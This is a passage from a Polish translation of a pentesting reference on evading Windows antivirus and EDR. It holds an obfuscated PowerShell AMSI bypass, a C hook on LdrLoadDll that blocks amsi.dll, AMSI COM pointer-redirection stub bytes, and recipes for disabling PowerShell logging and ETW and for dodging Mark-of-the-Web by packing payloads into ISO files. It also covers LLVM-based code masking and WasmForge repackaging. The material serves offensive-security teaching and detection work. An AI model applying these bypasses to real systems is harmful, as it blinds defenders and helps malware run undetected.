      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Pamiętaj, że ten kod prawdopodobnie zostanie oznaczony, gdy tylko ukaże się ten wpis, więc jeśli chcesz pozostać niewykryty, nie publikuj żadnego kodu.

**Łatanie pamięci**

Ta technika została pierwotnie odkryta przez [@RastaMouse](https://twitter.com/_RastaMouse/) i polega na znalezieniu adresu funkcji „AmsiScanBuffer” w pliku amsi.dll (odpowiedzialnej za skanowanie danych wejściowych dostarczonych przez użytkownika) i nadpisaniu jej instrukcjami zwracającymi kod E_INVALIDARG. W ten sposób wynik właściwego skanowania będzie wynosił 0, co zostanie zinterpretowane jako wynik wskazujący na brak zagrożenia.

> [!TIP]
> Przeczytaj [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/), aby zapoznać się ze szczegółowym wyjaśnieniem.

Istnieje też wiele innych technik omijania AMSI w PowerShellu. Więcej informacji znajdziesz na [**tej stronie**](basic-powershell-for-pentesters/index.html#amsi-bypass) i w [**tym repozytorium**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell).

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Przemycanie ScriptBlock w PowerShellu za pomocą niedopasowanych węzłów AST

PowerShellowy `ScriptBlockAst` może łączyć **zakres źródłowy** jednego przeanalizowanego bloku z **wykonywalnym `EndBlock`** innego.<sup>[[58]](#references)[[59]](#references)</sup> AMSI i rejestrowanie bloków skryptu mogą otrzymać nieszkodliwy zakres, podczas gdy PowerShell kompiluje podstawione instrukcje.<sup>[[58]](#references)</sup> W przeciwieństwie do opisanych wyżej poprawek `amsi.dll` nie modyfikuje to AMSI.<sup>[[58]](#references)</sup> Niedopasowanie dotyczy spreparowanego bloku skryptu, a nie kolejnych skryptów w procesie.<sup>[[58]](#references)</sup>

Poniższy nieszkodliwy przykład tworzy takie niedopasowanie i wywołuje wynik. Zakres mówi `Hello`; skopiowany blok końcowy uruchamia zamiast tego `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Opublikowane fragmenty kodu PowerShell tworzą `$sb`, ale go **nie** wywołują; aby pokazać niedopasowanie w tym samodzielnym przykładzie, potrzebne jest `& $sb`. Niewykorzystywana inicjalizacja `System.Net.WebClient` nie jest częścią mechanizmu AST.<sup>[[59]](#references)[[60]](#references)</sup> Rejestrowanie bloków skryptu może zapisywać mylący tekst, ale rejestrowanie modułów nadal może ujawnić uruchamiane polecenia.<sup>[[58]](#references)[[60]](#references)</sup> Nie jest to całkowite obejście rejestrowania. Osobny [przykład modułu PowerShell i rozpoznawania poleceń cmdlet](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) ma inne wymagania wstępne.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Przekierowanie wskaźnika skanowania AMSI COM zamiast modyfikowania `AmsiScanBuffer`

Inna metoda obejścia działająca lokalnie w procesie pozostawia punkt wejścia `AmsiScanBuffer` bez zmian. W opisanym 64-bitowym module ładującym .NET obiekt COM AMSI jest tworzony na podstawie CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` zwraca wskaźnik interfejsu, a jego gniazdo w vtable pod przesunięciem `0x18` jest używane jako cel wywołania skanowania. Moduł ładujący modyfikuje natywny wskaźnik funkcji `Console.Clear()`, zastępując go krótkim kodem pośredniczącym x64, zmienia ten wpis vtable na kod pośredniczący za pomocą `VirtualProtect()`, a następnie przywraca pierwotną ochronę strony. Wymagane są zarówno 64-bitowa szerokość wskaźnika, jak i oczekiwany układ COM; nie jest to ogólne przesunięcie dla dowolnych interfejsów AMSI ani kompilacji. Wcześniej zaobserwowane etapy to [ładowanie podpisanego pliku pobocznego AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) oraz [deserializacja RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Zaobserwowane bajty kodu pośredniczącego to `41 C7 00 01 00 00 00 33 C0 C3`: zapisują **1** pod wskaźnik wyniku w `r8` i zwracają **0** w `eax`. W związku z tym podane twierdzenie, że wynik skanowania to `AMSI_RESULT_CLEAN` (0), myli wartość zwracaną `S_OK` z wyliczeniową wartością wyniku. Zgodnie z udokumentowaną kolejnością wartości `AMSI_RESULT` wynik **1** oznacza `AMSI_RESULT_NOT_DETECTED`; nadal znajduje się poniżej progu wykrywania.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Blokowanie AMSI przez uniemożliwienie załadowania amsi.dll (przechwycenie LdrLoadDll)

AMSI jest inicjowane dopiero po załadowaniu `amsi.dll` do bieżącego procesu. Solidną metodą obejścia, niezależną od języka, jest umieszczenie haka w trybie użytkownika na `ntdll!LdrLoadDll`, który zwraca błąd, gdy żądanym modułem jest `amsi.dll`. W rezultacie AMSI nigdy się nie ładuje i w tym procesie nie są przeprowadzane żadne skanowania.<sup>[[23]](#references)</sup>

Zarys implementacji (pseudokod C/C++ x64):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Uwagi
- Działa tak samo w PowerShellu, WScript/CScript oraz niestandardowych modułach ładujących (czyli wszędzie tam, gdzie w przeciwnym razie załadowano by AMSI).
- W połączeniu z przekazywaniem skryptów przez stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) pozwala uniknąć długich artefaktów w wierszu poleceń.
- Zaobserwowano użycie przez moduły ładujące uruchamiane za pośrednictwem LOLBins (np. `regsvr32` wywołujący `DllRegisterServer`).

Narzędzie **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** również generuje skrypt do omijania AMSI.
Narzędzie **[https://amsibypass.com/](https://amsibypass.com/)** również generuje skrypt do omijania AMSI bez wykrycia przez sygnatury; w tym celu losuje funkcje zdefiniowane przez użytkownika, zmienne i wyrażenia znakowe, a także losowo zmienia wielkość liter w słowach kluczowych PowerShella.

**Usuń wykrytą sygnaturę**

Możesz użyć narzędzia takiego jak **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** i **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** , aby usunąć wykrytą sygnaturę AMSI z pamięci bieżącego procesu. To narzędzie skanuje pamięć bieżącego procesu w poszukiwaniu sygnatury AMSI, a następnie nadpisuje ją instrukcjami NOP, skutecznie usuwając ją z pamięci.

**Produkty AV/EDR korzystające z AMSI**

Listę produktów AV/EDR korzystających z AMSI znajdziesz na stronie **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Użyj PowerShell w wersji 2**
Jeśli używasz PowerShella w wersji 2, AMSI nie zostanie załadowane, więc możesz uruchamiać skrypty bez skanowania ich przez AMSI. Możesz to zrobić w następujący sposób:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Rejestrowanie PS

Rejestrowanie PowerShella to funkcja umożliwiająca zapisywanie wszystkich poleceń PowerShella wykonywanych w systemie. Może być przydatna do audytów i rozwiązywania problemów, ale może też stanowić **problem dla atakujących, którzy chcą uniknąć wykrycia**.

Aby ominąć rejestrowanie PowerShella, możesz zastosować następujące techniki:

- **Wyłącz transkrypcję PowerShella i rejestrowanie modułów**: możesz w tym celu użyć narzędzia [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs).
- **Użyj PowerShell w wersji 2**: jeśli używasz PowerShella w wersji 2, AMSI nie zostanie załadowane, więc możesz uruchamiać skrypty bez skanowania ich przez AMSI. Możesz to zrobić w następujący sposób: `powershell.exe -version 2`
- **Użyj niezarządzanej sesji PowerShella**: użyj [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell), aby uruchomić PowerShell bez uruchamiania procesu `powershell.exe` (takie podejście stosuje `powerpick` z Cobalt Strike). Pozwala to ominąć mechanizmy kontroli powiązane konkretnie z procesem `powershell.exe`, ale samo w sobie nie wyłącza AMSI, rejestrowania bloków skryptu ani innych zabezpieczeń PowerShella; zakres ochrony zależy od środowiska uruchomieniowego i implementacji hosta.


## <span class="translation-source-anchor" id="obfuscation"></span>Obfuskacja

> [!TIP]
> Wiele technik obfuskacji polega na szyfrowaniu danych, co zwiększa entropię pliku binarnego i ułatwia jego wykrycie przez systemy AV i EDR. Zachowaj ostrożność i stosuj szyfrowanie tylko do wybranych fragmentów kodu, które są wrażliwe lub mają pozostać ukryte.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Dekodowanie plików binarnych .NET chronionych przez ConfuserEx

Podczas analizy złośliwego oprogramowania wykorzystującego ConfuserEx 2 (lub jego komercyjne forki) często napotyka się kilka warstw zabezpieczeń, które blokują dekompilatory i piaskownice.  Poniższy proces niezawodnie **przywraca IL zbliżony do oryginału** , który można następnie zdekompilować do C# za pomocą narzędzi takich jak dnSpy lub ILSpy.<sup>[[10]](#references)</sup>

1.  Usuwanie zabezpieczenia przed modyfikacją – ConfuserEx szyfruje każde *ciało metody* i odszyfrowuje je w statycznym konstruktorze *modułu* (`<Module>.cctor`).  Modyfikuje również sumę kontrolną PE, przez co każda zmiana powoduje awarię pliku binarnego.  Użyj **AntiTamperKiller** , aby zlokalizować zaszyfrowane tabele metadanych, odzyskać klucze XOR i zapisać oczyszczony zestaw:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Dane wyjściowe zawierają 6 parametrów zabezpieczenia przed modyfikacją (`key0-key3`, `nameHash`, `internKey`), które mogą się przydać przy tworzeniu własnego programu rozpakowującego.

2.  Odzyskiwanie symboli i przepływu sterowania – przekaż *oczyszczony* plik do **de4dot-cex** (for­ka de4dot obsługującego ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Flagi:
     • `-p crx` – wybiera profil ConfuserEx 2
     • de4dot cofnie spłaszczanie przepływu sterowania, przywróci oryginalne przestrzenie nazw, klasy i nazwy zmiennych oraz odszyfruje stałe ciągi znaków.

3.  Usuwanie wywołań pośredniczących – ConfuserEx zastępuje bezpośrednie wywołania metod lekkimi opakowaniami (tzw. *wywołaniami proxy*), aby jeszcze bardziej utrudnić dekompilację. Usuń je za pomocą **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Po tym kroku powinny być widoczne standardowe interfejsy API .NET, takie jak `Convert.FromBase64String` lub `AES.Create()`, zamiast nieprzejrzystych funkcji opakowujących (`Class8.smethod_10`, …).

4.  Ręczne czyszczenie – uruchom wynikowy plik binarny w dnSpy i wyszukaj duże bloki Base64 lub użycie `RijndaelManaged`/`TripleDESCryptoServiceProvider`, aby znaleźć *prawdziwy* ładunek. Często malware przechowuje go jako tablicę bajtów zakodowaną w formacie TLV, inicjalizowaną wewnątrz `<Module>.byte_0`.

Powyższy łańcuch odtwarza przepływ wykonania **bez** konieczności uruchamiania złośliwej próbki – jest to przydatne podczas pracy na odłączonej od sieci stacji roboczej.

> 🛈  ConfuserEx tworzy atrybut niestandardowy o nazwie `ConfusedByAttribute`, którego można użyć jako wskaźnika IOC do automatycznej wstępnej selekcji próbek.

#### <span class="translation-source-anchor" id="one-liner"></span>Jednolinijkowiec
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: zaciemniacz kodu C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Celem tego projektu jest udostępnienie otwartoźródłowego forka zestawu kompilacyjnego [LLVM](http://www.llvm.org/), który zwiększa bezpieczeństwo oprogramowania dzięki [zaciemnianiu kodu](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) i zabezpieczeniom przed manipulacją.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator demonstruje, jak wykorzystać język `C++11/14` do generowania zaciemnionego kodu w czasie kompilacji, bez użycia zewnętrznych narzędzi i bez modyfikowania kompilatora.
- [**obfy**](https://github.com/fritzone/obfy): Dodaje warstwę zaciemnionych operacji generowanych przez framework metaprogramowania szablonów C++, co nieco utrudnia życie osobie próbującej złamać aplikację.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz to obfuskator binarny x64, który potrafi zaciemniać różne pliki PE, w tym: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame to prosty silnik kodu metamorficznego dla dowolnych plików wykonywalnych.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator to framework do precyzyjnego zaciemniania kodu w językach obsługiwanych przez LLVM, wykorzystujący ROP (programowanie zorientowane na powroty). ROPfuscator zaciemnia program na poziomie kodu asemblera, przekształcając zwykłe instrukcje w łańcuchy ROP, co burzy nasze intuicyjne wyobrażenie o normalnym przepływie sterowania.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt to program do szyfrowania plików PE .NET, napisany w języku Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor potrafi konwertować istniejące pliki EXE/DLL do postaci shellcode’u, a następnie je ładować

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Wspomagane przez kompilator LLVM maskowanie poszczególnych funkcji

Zamiast maskować cały implant tylko na czas uśpienia, zmodyfikowany backend LLVM X86 może utrzymywać wybrane funkcje w postaci maskowanej operacją XOR, gdy są nieaktywne. Proof of concept Function Peekaboo wybiera zdemanglowane nazwy zawierające `REG_`, wstawia niezależne od położenia procedury wejścia/wyjścia wokół końcowego kodu maszynowego i generuje jeden współdzielony program obsługi maskowania w sekcji `.text`; podpisy na poziomie źródłowym i konwencja wywołań Windows x64 pozostają niezmienione.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Transformacja przepływu sterowania w backendzie

Należy ją przeprowadzić po wyborze instrukcji i optymalizacji, ponieważ transformacja musi objąć **każdą wygenerowaną instrukcję powrotu** i uwzględniać dokładny układ kodu x86. Przed emisją kodu przejście `MachineFunctionPass` znajduje ostatnią instrukcję `MachineInstr::isReturn()`, usuwa ją, aby końcowa ścieżka przechodziła dalej do dołączonego epilogu, a wcześniejsze instrukcje powrotu zastępuje przez `JMP_1 handler`. Zachowaj generowane przez kompilator zwalnianie stosu i ramki poprzedzające każdą instrukcję powrotu; przekieruj wyłącznie samą instrukcję powrotu.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` i `emitFunctionBodyEnd()` emitują stuby dla poszczególnych funkcji, a `emitEndOfAsmFile()` emituje procedurę obsługi. Symbole współdzielone między etapami emisji pozwalają, by skok w prologu prowadził do późniejszego epilogu; dla ręcznie emitowanego krótkiego skoku `je` zapisz `0F 84`, a następnie czterobajtowe wyrażenie MC `target - address_after_je`. Wywołania i skoki do procedury obsługi można zamiast tego emitować jako obiekty `MCInst` (`CALL64pcrel32` i `JMP_1`). Jeśli funkcja nie została wybrana i niczego nie zmieniono, przebieg musi zwrócić `false`; PoC niepoprawnie zwraca na tej ścieżce `true`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadane i inicjalizacja przed CRT

PoC umieszcza klucz XOR oraz 16-bajtowe rekordy zawierające wskaźnik do funkcji relokowany przez loader i długość ustalaną w czasie wykonywania w sekcji `.funcmeta`. Chociaż pole C ma typ `uint32_t`, procedura obsługi odczytuje QWORD pod przesunięciem rekordu `+8`, obejmując długość i jej dopełnienie, a następnie przesuwa się o `0x10` bajtów do kolejnego rekordu. Nazwy sekcji PE mogą mieć najwyżej osiem bajtów, dlatego wyszukiwanie w czasie wykonywania znajduje `.funcmet`. Zewnętrzny program modyfikujący dodaje wykonywalną sekcję `.stub`, zapisuje w niej starą RVA punktu wejścia i przekierowuje `AddressOfEntryPoint`; stub PIC pobiera bazę obrazu z `gs:[0x60]` → `[PEB+0x10]`, przechodzi po importach PE32+, aby rozwiązać adres już zaimportowanej funkcji `VirtualProtect`, i uruchamia się przed CRT.<sup>[[38]](#references)[[39]](#references)</sup>

Inicjalizacja ustawia znacznik w `gs:[0xE8]` i wywołuje każdą funkcję z metadanych. Jej prolog, który pozostaje czytelny przez cały czas, zapisuje początek funkcji w `gs:[0xF0]`, wykrywa znacznik i pomija wciąż odszyfrowane ciało. Epilog używa następnie `call handler`; po zapisaniu przez procedurę obsługi 13 rejestrów ( `0x68` bajtów) adres powrotu pod `[rsp+0x68]` wskazuje koniec przekształconej funkcji, więc wartość `end - start` można zapisać w jej rekordzie metadanych. Po zamaskowaniu wszystkich ciał stub usuwa znacznik i wykonuje skok do `ImageBase + original_entry_point_RVA`.<sup>[[38]](#references)[[39]](#references)</sup>

Podczas zwykłego wywołania prolog wywołuje tę samą symetryczną procedurę obsługi, aby odszyfrować ciało funkcji. Końcowa ścieżka przechodzi do dołączonego epilogu, a każdy wcześniejszy punkt powrotu skacze bezpośrednio do wspólnej procedury obsługi. Zwykły epilog również używa `jmp handler`, a nie `call`, więc po ponownym zamaskowaniu `ret` procedury obsługi pobiera adres powrotu pierwotnego wywołującego, zachowując wynik funkcji w `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Prymityw maskowania i wskaźniki analityczne

Procedura obsługi odnajduje bieżący rekord, pomija stały, widoczny prolog (w tej kompilacji `0x46` bajtów), zmienia ochronę pozostałej części na `PAGE_EXECUTE_READWRITE`, wykonuje XOR bajt po bajcie z najmłodszym bajtem klucza, a następnie ustawia ochronę na `PAGE_EXECUTE_READ`. Ta sama pętla odszyfrowuje więc ciało przy wejściu i szyfruje je przy każdym zwykłym wyjściu.<sup>[[38]](#references)[[39]](#references)</sup>

Do łatwo wykrywalnych wskaźników tego rozwiązania należą:<sup>[[38]](#references)[[39]](#references)</sup>

- punkt wejścia wewnątrz wykonywalnej sekcji `.stub` oraz sekcja `.funcmet` zawierająca klucz i relokowane wskaźniki do `.text`;
- parsowanie PEB, tablicy importów i tablicy sekcji przed CRT, a następnie wywołania przez każdy wskaźnik z metadanych;
- identyczne prologi PIC w układzie `call`/`pop` oraz wiele punktów powrotu przekierowanych do jednej procedury obsługi;
- zapisuje do `gs:[0xE8]`, `gs:[0xF0]` i `gs:[0xF8]`, po czym wielokrotnie wykonuje przejścia `VirtualProtect` i zapisuje bajty za pomocą XOR do stron wykonywalnych mapowanych z obrazu.

To unikanie skanerów pamięci, a nie ochrona kryptograficzna: zmodyfikowany plik nadal zawiera oryginalny, jawny kod, a debuger może zatrzymać się na `VirtualProtect` lub pętli XOR i zrzucić aktywną funkcję. Jednobajtowy XOR, czytelne metadane i stała granica `0x46` również sprawiają, że odzyskanie danych offline jest proste.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Sloty TEB w PoC są lokalne dla wątku, ale zmodyfikowane strony kodu są współdzielone w całym procesie. Współbieżne lub rekurencyjne wejście może zatem ponownie przełączać instrukcje, gdy wykonuje je inne wywołanie; wyjątki i wyjścia nielokalne również mogą ominąć ponowne szyfrowanie. Solidna implementacja musi synchronizować przejścia, przywracać ochronę faktycznie zwróconą przez `lpflOldProtect`, unikać długości stubów zakodowanych na stałe, sprawdzić ścieżki zarówno `call`, jak i `jmp` pod kątem wyrównania stosu x64 oraz wywołać `FlushInstructionCache` po ponownym zapisaniu bajtów wykonywalnych. Firma Microsoft wyraźnie wskazuje, że to wywołujący odpowiada za spójność pamięci podręcznej instrukcji po zmodyfikowaniu kodu wykonywalnego.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen i MoTW

Być może widziałeś ten ekran podczas pobierania niektórych plików wykonywalnych z Internetu i ich uruchamiania.

Microsoft Defender SmartScreen to mechanizm zabezpieczeń, który ma chronić użytkownika końcowego przed uruchamianiem potencjalnie złośliwych aplikacji.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen działa głównie w oparciu o reputację, co oznacza, że aplikacje pobierane rzadko wywołują SmartScreen, który ostrzega użytkownika końcowego i uniemożliwia mu uruchomienie pliku (choć nadal można go uruchomić, klikając „Więcej informacji” -> „Uruchom mimo to”).

**MoTW** (Mark of The Web) to [alternatywny strumień danych NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) o nazwie Zone.Identifier, tworzony automatycznie podczas pobierania plików z Internetu, wraz z adresem URL, z którego plik został pobrany.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Sprawdzanie ADS Zone.Identifier pliku pobranego z Internetu.</p></figcaption></figure>

> [!TIP]
> Warto zauważyć, że pliki wykonywalne podpisane **zaufanym** certyfikatem podpisywania **nie wywołają SmartScreen**.

Bardzo skutecznym sposobem zapobiegania oznaczeniu ładunków znacznikiem Mark of The Web jest umieszczenie ich w kontenerze, na przykład w pliku ISO. Dzieje się tak, ponieważ Mark-of-the-Web (MOTW) **nie może** zostać zastosowany do woluminów **innych niż NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) to narzędzie pakujące ładunki do kontenerów wyjściowych, aby ominąć Mark-of-the-Web.

Przykładowe użycie:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Oto demonstracja omijania SmartScreen przez pakowanie ładunków w pliki ISO za pomocą [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) to zaawansowany mechanizm rejestrowania zdarzeń w systemie Windows, który umożliwia aplikacjom i składnikom systemu **rejestrowanie zdarzeń**. Mogą go jednak również wykorzystywać produkty zabezpieczające do monitorowania i wykrywania złośliwych działań.

Podobnie jak AMSI można wyłączyć (ominąć), tak samo można sprawić, by funkcja **`EtwEventWrite`** procesu w przestrzeni użytkownika natychmiast wracała bez rejestrowania zdarzeń. Osiąga się to przez zmodyfikowanie funkcji w pamięci tak, aby natychmiast wracała, co skutecznie wyłącza rejestrowanie ETW dla tego procesu.

Więcej informacji znajdziesz w **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) i [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Refleksja zestawów C#

Ładowanie plików binarnych C# do pamięci jest znane od dłuższego czasu i nadal stanowi bardzo skuteczny sposób uruchamiania narzędzi post-exploitation bez wykrycia przez program antywirusowy.

Ponieważ ładunek zostanie załadowany bezpośrednio do pamięci, bez zapisywania na dysku, będziemy musieli zadbać jedynie o załatanie AMSI na potrzeby całego procesu.

Większość platform C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc itp.) umożliwia już wykonywanie zestawów C# bezpośrednio w pamięci, ale można to zrobić na różne sposoby:

- **Rozgałęź\&i uruchom**

Polega to na **uruchomieniu nowego procesu ofiarnego**, wstrzyknięciu do niego złośliwego kodu post-exploitation, wykonaniu tego kodu, a po zakończeniu — zabiciu nowego procesu. Ta metoda ma zarówno zalety, jak i wady. Jej zaletą jest to, że wykonanie odbywa się **poza** procesem naszego implantu Beacon. Oznacza to, że jeśli coś pójdzie nie tak podczas działań post-exploitation lub zostaniemy wykryci, **znacznie wzrasta** szansa, że nasz **implant przetrwa.** Wadą jest **większe prawdopodobieństwo** wykrycia przez **mechanizmy wykrywania behawioralnego**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **W linii**

Chodzi o wstrzyknięcie złośliwego kodu post-exploitation **do jego własnego procesu**. Dzięki temu można uniknąć tworzenia nowego procesu i skanowania go przez program antywirusowy, ale wadą jest **znacznie większe** ryzyko **utraty beacona** , ponieważ proces może ulec awarii, jeśli coś pójdzie nie tak podczas wykonywania ładunku.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Jeśli chcesz dowiedzieć się więcej o ładowaniu zestawów C#, przeczytaj ten artykuł [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) oraz zapoznaj się z ich BOF-em InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Zestawy C# można też ładować **z PowerShella**. Zobacz [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) oraz [film S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Przepakowywanie narzędzi .NET do WebAssembly za pomocą NativeAOT (WasmForge)

Standardowe techniki `execute-assembly` zachowują rozpoznawalny kod MSIL i ostatecznie inicjują środowisko CLR. **WasmForge** zmienia zamiast tego środowisko wykonywania: przenosi projekt C# na eksperymentalny cel NativeAOT-LLVM WASI, kompiluje go z wyprzedzeniem do WebAssembly i osadza ten moduł w hoście PE dla systemu Windows opartym na Wazero. Powstały proces nie wymaga środowiska CLR, JIT ani hosta `dotnet` systemu docelowego, dlatego reguły oparte wyłącznie na nazwach zestawów zarządzanych, ładowaniu CLR, AMSI lub telemetrii ETW platformy .NET tracą bezpośredni wgląd. To technika unikania wykrycia i przepakowywania, a nie obejście granicy uprawnień — kod gościa zachowuje uprawnienia oryginalnego narzędzia i jego obserwowalne zachowanie w systemie operacyjnym.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Kompilowanie projektu C#

Zalecanym sposobem kompilacji jest użycie środowiska Docker projektu, które zawiera pakiet .NET 10 SDK, obciążenie NativeAOT-LLVM, WASI SDK 24.0, linker i zależności do podpisywania. Plik `.csproj` jest wykrywany automatycznie; jednorazowa kompilacja wykonuje migrację, poprawki zgodności, kompilację WASM, tworzenie pliku PE i podpisywanie.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Na potrzeby rozwiązywania problemów lub przeglądu wygenerowanego kodu podziel proces na `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` oraz końcowy etap `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. Obraz kompilacyjny używa również otoki `wasm-component-ld`, aby uniknąć kodowania komponentów WASI Preview 2 i wygenerować zwykły moduł, którego oczekuje osadzone środowisko uruchomieniowe.<sup>[[44]](#references)[[45]](#references)</sup>

